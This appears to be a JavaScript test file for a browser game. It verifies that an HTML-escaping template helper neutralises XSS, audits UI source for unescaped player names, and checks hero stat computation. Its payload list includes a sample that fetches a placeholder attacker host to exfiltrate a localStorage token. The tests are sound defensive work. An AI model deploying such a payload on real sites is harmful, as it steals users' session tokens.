import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import path from 'node:path';
import { escapeHtml, html, raw, cleanPlayerText } from '../shared/escape.js';
import { computeHeroStats, createAuthoritativeStarterCharacter } from '../shared/rules.js';

const XSS_PAYLOADS = [
  '<img src=x onerror="fetch(\'https://evil.example/?t=\'+localStorage.token)">',
  '"><svg/onload=alert(1)>',
  "<script>alert('xss')</script>",
  '`${alert(1)}`',
  '&quot;<iframe src="javascript:alert(1)"></iframe>'
];

test('Auto-escaping html tagged template literal neutralizes all XSS payloads while supporting raw() fragments', () => {
  for (const payload of XSS_PAYLOADS) {
    const rendered = html`<div class="row" data-name="${payload}"><span>${payload}</span>${raw('<b>OK</b>')}</div>`;
    assert.doesNotMatch(rendered, /<img|<svg|<script|<iframe/i, `Raw tag leaked for payload: ${payload}`);
    assert.ok(rendered.includes('<b>OK</b>'), 'Trusted raw() markup must remain intact');
    assert.ok(rendered.includes(escapeHtml(payload)), 'Interpolated payload must be escaped');
  }
  const items = ['<b onclick=x>', 'Normal'];
  const listHtml = html`<ul>${items.map(x => raw(html`<li>${x}</li>`))}</ul>`;
  assert.equal(listHtml, '<ul><li>&lt;b onclick=x&gt;</li><li>Normal</li></ul>');
});

test('UI XSS static audit: every player-controlled identifier interpolated in UI HTML uses escapeHtml()', () => {
  const uiFiles = [
    'src/ui/hud.js',
    'src/ui/panels.js',
    ...(fs.existsSync('src/ui/panels')
      ? fs.readdirSync('src/ui/panels').filter(f => f.endsWith('.js')).map(f => path.join('src/ui/panels', f))
      : [])
  ];
  // Match raw `${...}` interpolations referencing player-controlled fields without escapeHtml/cleanPlayerText
  const riskyExpr = /\$\{([^}]*\b(?:lfg\.note|listing\.note|g\.notice|m\.text|p\.name|m\.name|member\.name|leaderName|fromName|sellerName|buyerName|heroTitle|guildTag|guildName|playerName|accountKey)\b[^}]*)\}/g;
  const leaks = [];
  for (const file of uiFiles) {
    const src = fs.readFileSync(file, 'utf8');
    // Only inspect lines building actual HTML markup (skip safe textContent / canvas fillText / plain chat strings)
    const lines = src.split('\n');
    lines.forEach((line, idx) => {
      if (/\.textContent\s*=|ctx\.(?:fillText|strokeText)|addChat\(|\bconst titleTag\b/.test(line)) return;
      if (!/<[a-z/!]/i.test(line) && !line.includes('innerHTML')) return;
      let match;
      riskyExpr.lastIndex = 0;
      while ((match = riskyExpr.exec(line)) !== null) {
        const expr = match[1];
        if (/escapeHtml\(|cleanPlayerText\(|Number\(|Math\.|\.length|===|!==|\?\s*['"][^'"]*['"]\s*:\s*['"][^'"]*['"]/.test(expr)) continue;
        if (/\b(cls|z|zone|quest|mob|npc|itm|item|rec|shop|offer|t|tree|node|pet|ach|rep|boss|skill)\.(name|title)\b/.test(expr)) continue;
        if (/^\s*(?:t\.|s\.classData|ZONES|CLASS_DATA|FACTION_DATA)/.test(expr)) continue;
        if (/\b(note|notice|leaderName|fromName|sellerName|buyerName|heroTitle|guildTag|guildName|playerName|accountKey)\b/.test(expr)) {
          leaks.push(`${file}:${idx + 1}: \${${expr.trim()}}`);
        }
      }
    });
  }
  assert.deepEqual(leaks, [], `Unescaped player-controlled interpolations detected:\n${leaks.join('\n')}`);
});

test('Single Source of Truth: computeHeroStats produces deterministic unified base stats across classes, gear, and talents', () => {
  const char = createAuthoritativeStarterCharacter({ playerName: 'ParityHero', classId: 'dk', factionId: 'alliance' });
  char.level = 35;
  char.masterLevel = 8;
  char.muStats = { str: 80, agi: 40, vit: 50, ene: 20, cmd: 0 };
  char.talents = { dk_p1: 3, dk_p2: 2, dk_f1: 3, dk_b1: 2 };
  char.masterTalents = { m_dmg: 4, m_def: 3, m_double: 2 };
  char.heroicPath = 'dk_warlord';
  char.apexPoints = 4;

  const stats = computeHeroStats(char);
  assert.ok(stats.maxHp > 1200);
  assert.ok(stats.maxSd > 1000);
  assert.ok(stats.ap > 200);
  assert.ok(stats.armor > 150);
  assert.ok(stats.totalMu.str > 100);
  assert.ok(stats.iLvl >= 1);
  assert.ok(Array.isArray(stats.activeSetBonus));
  assert.ok(stats.healMult >= 1.0);
  assert.ok(stats.baseDmgMult >= 1.0);
  assert.equal(cleanPlayerText('<script>bad</script>', 40).includes('<'), false);
});
